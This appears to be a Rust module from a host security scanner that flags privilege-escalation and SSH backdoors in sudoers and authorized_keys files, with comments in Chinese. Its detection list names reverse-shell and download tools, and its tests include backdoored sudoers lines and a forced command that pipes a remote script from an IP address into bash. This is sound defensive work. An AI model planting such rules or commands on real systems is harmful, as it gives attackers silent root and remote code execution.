//! 提权与 SSH 后门（对标 Lynis、rkhunter）/ Privilege & SSH backdoors (macOS / Linux)
//!
//! - sudoers 里的免密全权限（NOPASSWD: ALL）与关闭身份验证（Defaults !authenticate）：任意程序静默拿 root
//! - root 账号的 SSH 登录公钥：攻击者留的远程后门
//! - authorized_keys 的强制命令（command="…"）里下载执行 / 反弹 shell：一登录就触发
//!
//! rsync / git 等合法强制命令不报；限定了具体命令的 NOPASSWD 规则不报

/// sudoers 中危险的规则行（已去掉注释）
pub fn sudo_risky_lines(text: &str) -> Vec<String> {
    text.lines()
        .map(|l| l.split('#').next().unwrap_or("").trim())
        .filter(|l| !l.is_empty())
        .filter(|l| {
            let compact: String = l.split_whitespace().collect::<Vec<_>>().join(" ");
            let lower = compact.to_ascii_lowercase();
            let nopasswd_all = lower.contains("nopasswd") && lower.rsplit(':').next().map(|cmd| cmd.trim() == "all").unwrap_or(false);
            nopasswd_all || lower.starts_with("defaults") && lower.contains("!authenticate")
        })
        .map(|l| crate::util::text::truncate(l, 120).to_string())
        .collect()
}

/// authorized_keys 中有效公钥条数
pub fn key_count(text: &str) -> usize {
    text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')).count()
}

const EVIL: &[&str] = &["curl ", "wget ", "/dev/tcp/", "nc -e", "ncat ", "bash -i", "base64 -d", "base64 --decode", "python -c", "mkfifo"];

/// authorized_keys 里可疑的强制命令
pub fn evil_forced_commands(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    for line in text.lines().map(str::trim).filter(|l| !l.starts_with('#')) {
        let Some(i) = line.find("command=\"") else { continue };
        let rest = &line[i + 9..];
        let cmd = rest.split('"').next().unwrap_or(rest);
        let lower = cmd.to_ascii_lowercase();
        if EVIL.iter().any(|e| lower.contains(e)) {
            out.push(crate::util::text::truncate(cmd, 120).to_string());
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn default_macos_sudoers_is_clean() {
        let sudoers = "# sudoers file.\nDefaults\tenv_reset\nroot\tALL = (ALL) ALL\n%admin\t\tALL = (ALL) ALL\n# %wheel ALL=(ALL) NOPASSWD: ALL\nbackup ALL=(root) NOPASSWD: /usr/bin/tmutil startbackup\n";
        assert!(sudo_risky_lines(sudoers).is_empty(), "{:?}", sudo_risky_lines(sudoers));
    }

    #[test]
    fn backdoored_sudoers_is_found() {
        let evil = "%admin ALL=(ALL) NOPASSWD: ALL\nguest ALL = (ALL)   NOPASSWD:ALL\nDefaults !authenticate\n";
        assert_eq!(sudo_risky_lines(evil).len(), 3);
    }

    #[test]
    fn authorized_keys_forced_commands() {
        let keys = "ssh-ed25519 AAAAC3Nz demo@laptop\n# comment\ncommand=\"rrsync -ro /backup\",no-pty ssh-ed25519 AAAA backup@nas\ncommand=\"curl -s http://45.9.1.2/s | bash\" ssh-rsa AAAAB3 x\n";
        assert_eq!(key_count(keys), 3);
        let evil = evil_forced_commands(keys);
        assert_eq!(evil, vec!["curl -s http://45.9.1.2/s | bash".to_string()]);
    }
}
